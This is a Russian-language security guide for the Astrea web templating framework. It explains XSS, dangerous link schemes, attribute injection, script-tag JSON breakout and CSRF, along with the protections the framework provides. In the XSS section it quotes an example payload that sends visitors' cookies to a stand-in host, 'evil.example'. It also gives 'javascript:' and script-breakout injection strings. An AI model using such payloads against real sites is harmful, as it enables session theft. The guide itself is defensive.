# Безопасность

Интернет-магазин хранит данные покупателей и принимает заказы, поэтому его
постоянно пытаются взломать. Ниже — основные атаки простыми словами и то, как
Astrea от них защищает. Большая часть защиты работает сама; что нужно
включить — помечено.

## XSS: чужой скрипт на вашей странице

**Атака.** Злоумышленник оставляет отзыв с текстом
`<script>fetch("https://evil.example?c=" + document.cookie)</script>`. Если
сайт вставит отзыв в страницу как HTML, скрипт выполнится у каждого
посетителя и отправит злоумышленнику их данные.

**Защита — работает сама.** Каждое `#(...)` экранирует текст: `<` становится
`&lt;`, и браузер показывает его как буквы, а не как тег.

```html
<p class="review">#(review.text)</p>
```

Опасно только `raw()` — используйте его лишь для HTML, который создали сами.

## Опасные ссылки

**Атака.** В профиле продавца поле «сайт» со значением
`javascript:alert(document.cookie)`. Ссылка `<a href=...>` выполнит код по клику.

**Защита — работает сама.** В URL-атрибутах (`href`, `src`, `action`,
`hx-get`, `hx-post`, `formaction`, `poster`, …) разрешены только относительные
адреса, `http:`, `https:`, `mailto:`, `tel:`. Всё прочее заменяется на
`about:invalid#astrea-blocked`.

Нужны другие схемы — например, ссылки на Telegram и WhatsApp для чата
поддержки? Разрешите их явно:

```python
import astrea

astrea.configure(url_schemes=["tg", "whatsapp", "sms"])
```

`javascript:`, `vbscript:` и `data:` разрешить нельзя (кроме картинок
`data:image/...` в `src`).

## Параметры в ссылках

**Проблема.** `href=#(f"/search?q={query}")` при запросе `кеды&sort=price`
превратится в два параметра вместо одного, а `/` в названии сломает путь.

**Решение.** t-строки (буква `t` вместо `f`) кодируют каждую подстановку
правильно для её места в адресе:

```html
<a href=#(t"/search?q={query}")>Найти</a>     <!-- /search?q=%D0%BA%D0%B5%D0%B4%D1%8B%26sort%3Dprice -->
```

Подробно — [ссылки](urls.md).

## JavaScript в атрибутах

**Атака.** Атрибуты вроде `onclick`, `hx-on:click`, Alpine `x-data` содержат
код. Подставить туда строку от пользователя — то же, что выполнить её.

**Защита — работает сама.** В атрибутах `on*`, `hx-on*`, `x-*`, `:*`, `@*`,
`up-on-*`, `hx-vars` динамическое значение может быть только словарём или
списком — он станет JSON-данными:

```html
<div x-data=#({"open": False, "qty": cart.qty})>            <!-- можно: это данные -->
<button onclick=#(user_text)>                               <!-- TypeError при рендере -->
```

Для HTMX дополнительно запрещены строки, которые HTMX сам выполнит как код:
`hx-vals`/`hx-headers`, начинающиеся с `js:`, и фильтры `[...]` в `hx-trigger`.
Свой проверенный код — через `raw("...")`.

Используете Datastar или Vue? Включите их атрибуты (до импорта компонентов):

```python
from astrea.config import DATASTAR
astrea.configure(js_attr_prefixes=DATASTAR)
```

## JSON внутри `<script>`

**Проблема.** Разметка Schema.org для поисковиков (цена, наличие, рейтинг в
выдаче) и данные для аналитики пишутся JSON внутри `<script>`. Если сделать
это через `raw(json.dumps(data))`, товар с названием
`Кеды </script><script>alert(1)</script>` закроет тег и выполнит код.

**Решение.** `script_json` экранирует всё опасное:

```python
---
from astrea import script_json
product: object
---
return <head>
  #(script_json({"@context": "https://schema.org", "@type": "Product",
                 "name": product.name, "offers": {"@type": "Offer", "price": product.price,
                 "priceCurrency": "RUB"}}, type="application/ld+json"))
</head>
```

`Decimal`, даты и `UUID` сериализуются сами.

## CSRF: чужой сайт отправляет форму от вашего имени

**Атака.** Покупатель вошёл в ваш магазин и заходит на сайт злоумышленника.
Тот сайт незаметно отправляет форму `POST /account/email` на ваш магазин —
браузер приложит cookie покупателя, и почта аккаунта сменится.

**Защита — нужно включить.** `CSRFMiddleware` выдаёт каждому посетителю
секретный токен и требует его в каждом POST/PUT/PATCH/DELETE. Чужой сайт
токена не знает.

```python
from starlette.middleware import Middleware
from astrea.starlette import CSRFMiddleware

app = FastAPI(middleware=[Middleware(CSRFMiddleware)])
```

Токен нужно отправлять:

=== "HTMX-запросы"

    Один раз на `<body>` — HTMX добавит заголовок ко всем запросам:

    ```html
    <body hx-headers=#({"X-CSRF-Token": ctx.csrf_token})>
    ```

=== "Обычные формы"

    Скрытым полем — готовый компонент:

    ```html
    ---
    from astrea.contrib import CsrfInput
    ---
    <form method="post" action="/checkout">
      <CsrfInput />
      ...
    </form>
    ```

Запросы, которые браузер помечает как пришедшие с другого сайта (заголовки
`Sec-Fetch-Site`, `Origin`), отклоняются ещё до проверки токена. В продакшене
оставьте `secure=True` (по умолчанию): cookie будет передаваться только по HTTPS.

## CSP: последняя линия обороны

**Идея.** Заголовок `Content-Security-Policy` говорит браузеру: «выполняй
только скрипты с моего сайта и с этим одноразовым ключом (nonce)». Даже если
где-то пропущена уязвимость, внедрённый скрипт не запустится.

**Включение.**

```python
from astrea.starlette import CSPMiddleware

app = FastAPI(middleware=[Middleware(CSRFMiddleware), Middleware(CSPMiddleware)])
```

Свои встроенные скрипты помечайте ключом из контекста:

```html
<script nonce=#(ctx.csp_nonce)>
  #!raw:
    console.log("разрешённый скрипт")
</script>
```

HTMX под строгой политикой: в макете отключите его встроенные стили и
передайте nonce (так сделано в примере магазина):

```html
<meta name="htmx-config" content=#({"includeIndicatorStyles": False,
                                    "inlineScriptNonce": ctx.csp_nonce,
                                    "inlineStyleNonce": ctx.csp_nonce})>
```

Своя политика — словарь директив, `{nonce}` подставится:

```python
Middleware(CSPMiddleware, policy={
    "default-src": "'self'",
    "script-src": "'self' 'nonce-{nonce}' https://www.googletagmanager.com",
    "img-src": "'self' data: https://cdn.example.com",
})
```

!!! tip "Сначала — в режиме отчёта"
    `CSPMiddleware(report_only=True)` только сообщает о нарушениях в консоль
    браузера, ничего не блокируя. Удобно, чтобы проверить политику на живом сайте.

## Страница оплаты: целостность скриптов

Требование PCI DSS 4.0 (п. 6.4.3) — контролировать скрипты на странице оплаты.
Атрибут `integrity` с хешем файла не даст браузеру выполнить подменённый файл:

```html
<script src=#(assets.url("pay.js")) integrity=#(assets.integrity("pay.js")) defer></script>
```

Подробно — [статика](assets.md).

## Короткий чек-лист

- [x] экранирование, проверка ссылок и JS-атрибутов — работают сами;
- [ ] `CSRFMiddleware` + `hx-headers` на `<body>` + `<CsrfInput />` в формах;
- [ ] `CSPMiddleware` + настройки HTMX в макете;
- [ ] `script_json` для JSON в `<script>`, t-строки для ссылок с параметрами;
- [ ] `integrity` для скриптов на страницах оплаты.
